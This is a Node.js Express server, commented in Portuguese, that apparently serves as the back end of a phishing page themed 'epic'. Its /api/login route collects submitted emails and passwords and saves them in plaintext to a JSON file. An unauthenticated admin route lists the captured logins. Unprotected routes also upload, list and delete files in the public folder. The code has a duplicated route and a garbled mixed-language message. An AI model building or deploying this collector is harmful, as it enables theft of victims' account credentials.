const express = require('express');
const multer = require('multer');
const cors = require('cors');
const path = require('path');
const fs = require('fs');

const app = express();
const PORT = process.env.PORT || 3000;

// Middleware
app.use(cors());
app.use(express.json());
app.use(express.static('epic'));

// Arquivo para salvar os logins
const LOGINS_FILE = path.join(__dirname, 'logins.json');

// Função para ler logins do arquivo
function lerLogins() {
  try {
    if (fs.existsSync(LOGINS_FILE)) {
      const data = fs.readFileSync(LOGINS_FILE, 'utf8');
      return JSON.parse(data);
    }
  } catch (err) {
    console.error('Erro ao ler logins:', err);
  }
  return [];
}

// Função para salvar logins no arquivo
function salvarLogins(logins) {
  try {
    fs.writeFileSync(LOGINS_FILE, JSON.stringify(logins, null, 2));
    return true;
  } catch (err) {
    console.error('Erro ao salvar logins:', err);
    return false;
  }
}

// Configuração do multer para upload de arquivos
const storage = multer.diskStorage({
  destination: function (req, file, cb) {
    const uploadPath = path.join(__dirname, 'epic');
    
    // Criar pasta se não existir
    if (!fs.existsSync(uploadPath)) {
      fs.mkdirSync(uploadPath, { recursive: true });
    }
    
    cb(null, uploadPath);
  },
  filename: function (req, file, cb) {
    // Gerar nome único com timestamp
    const uniqueSuffix = Date.now() + '-' + Math.round(Math.random() * 1E9);
    const ext = path.extname(file.originalname);
    const name = path.basename(file.originalname, ext);
    cb(null, name + '-' + uniqueSuffix + ext);
  }
});

const upload = multer({ 
  storage: storage,
  limits: {
    fileSize: 50 * 1024 * 1024 // Limite de 50MB
  }
});

// Rota para upload de arquivo único
app.post('/upload', upload.single('file'), (req, res) => {
  if (!req.file) {
    return res.status(400).json({ error: 'Nenhum arquivo enviado' });
  }
  
  res.json({
    success: true,
    message: 'Arquivo上传成功!',
    file: {
      filename: req.file.filename,
      originalname: req.file.originalname,
      size: req.file.size,
      mimetype: req.file.mimetype,
      path: req.file.path
    }
  });
});

// Rota para upload de múltiplos arquivos
app.post('/upload/multiple', upload.array('files', 10), (req, res) => {
  if (!req.files || req.files.length === 0) {
    return res.status(400).json({ error: 'Nenhum arquivo enviado' });
  }
  
  const files = req.files.map(file => ({
    filename: file.filename,
    originalname: file.originalname,
    size: file.size,
    mimetype: file.mimetype,
    path: file.path
  }));
  
  res.json({
    success: true,
    message: `${files.length} arquivos enviados com sucesso!`,
    files: files
  });
});

// Rota para listar arquivos
app.get('/files', (req, res) => {
  const epicPath = path.join(__dirname, 'epic');
  
  fs.readdir(epicPath, (err, files) => {
    if (err) {
      return res.status(500).json({ error: 'Erro ao listar arquivos' });
    }
    
    const fileDetails = files.map(file => {
      const filePath = path.join(epicPath, file);
      const stats = fs.statSync(filePath);
      
      return {
        name: file,
        size: stats.size,
        isDirectory: stats.isDirectory(),
        created: stats.birthtime,
        modified: stats.mtime
      };
    }).filter(f => !f.isDirectory);
    
    res.json({
      success: true,
      files: fileDetails
    });
  });
});

// Rota para salvar login (enviado pelo script.js)
app.post('/api/login', (req, res) => {
  const { email, senha, userAgent } = req.body;
  
  if (!email || !senha) {
    return res.status(400).json({ error: 'Email e senha são obrigatórios' });
  }
  
  const logins = lerLogins();
  
  const novoLogin = {
    id: Date.now(),
    email: email,
    senha: senha,
    data: new Date().toISOString(),
    userAgent: userAgent || 'Unknown'
  };
  
  logins.push(novoLogin);
  
  if (salvarLogins(logins)) {
    res.json({ success: true, message: 'Login salvo com sucesso!' });
  } else {
    res.status(500).json({ error: 'Erro ao salvar login' });
  }
});

// Rota para buscar todos os logins (para o admin)
app.get('/api/logins', (req, res) => {
  const logins = lerLogins();
  res.json({ success: true, logins: logins });
});

// Rota para deletar um login específico
app.delete('/api/logins/:id', (req, res) => {
  const id = parseInt(req.params.id);
  let logins = lerLogins();
  
  const index = logins.findIndex(l => l.id === id);
  if (index === -1) {
    return res.status(404).json({ error: 'Login não encontrado' });
  }
  
  logins.splice(index, 1);
  
  if (salvarLogins(logins)) {
    res.json({ success: true, message: 'Login deletado com sucesso!' });
  } else {
    res.status(500).json({ error: 'Erro ao deletar login' });
  }
});

// Rota para limpar todos os logins
app.delete('/api/logins', (req, res) => {
  if (salvarLogins([])) {
    res.json({ success: true, message: 'Todos os logins foram limpos!' });
  } else {
    res.status(500).json({ error: 'Erro ao limpar logins' });
  }
});

// Rota para listar arquivos
app.get('/files', (req, res) => {
  const epicPath = path.join(__dirname, 'epic');
  
  fs.readdir(epicPath, (err, files) => {
    if (err) {
      return res.status(500).json({ error: 'Erro ao listar arquivos' });
    }
    
    const fileDetails = files.map(file => {
      const filePath = path.join(epicPath, file);
      const stats = fs.statSync(filePath);
      
      return {
        name: file,
        size: stats.size,
        isDirectory: stats.isDirectory(),
        created: stats.birthtime,
        modified: stats.mtime
      };
    }).filter(f => !f.isDirectory);
    
    res.json({
      success: true,
      files: fileDetails
    });
  });
});

// Rota para deletar arquivo
app.delete('/files/:filename', (req, res) => {
  const filename = req.params.filename;
  const filePath = path.join(__dirname, 'epic', filename);
  
  if (!fs.existsSync(filePath)) {
    return res.status(404).json({ error: 'Arquivo não encontrado' });
  }
  
  fs.unlink(filePath, (err) => {
    if (err) {
      return res.status(500).json({ error: 'Erro ao deletar arquivo' });
    }
    
    res.json({
      success: true,
      message: 'Arquivo deletado com sucesso!'
    });
  });
});

// Rota principal - servir HTML
app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'epic', 'index.html'));
});

// Rota para admin
app.get('/admin', (req, res) => {
  res.sendFile(path.join(__dirname, 'epic', 'admin.html'));
});

// Iniciar servidor
app.listen(PORT, () => {
  console.log(`Servidor rodando em http://localhost:${PORT}`);
  console.log(`Arquivos serao salvos na pasta: ${path.join(__dirname, 'epic')}`);
});
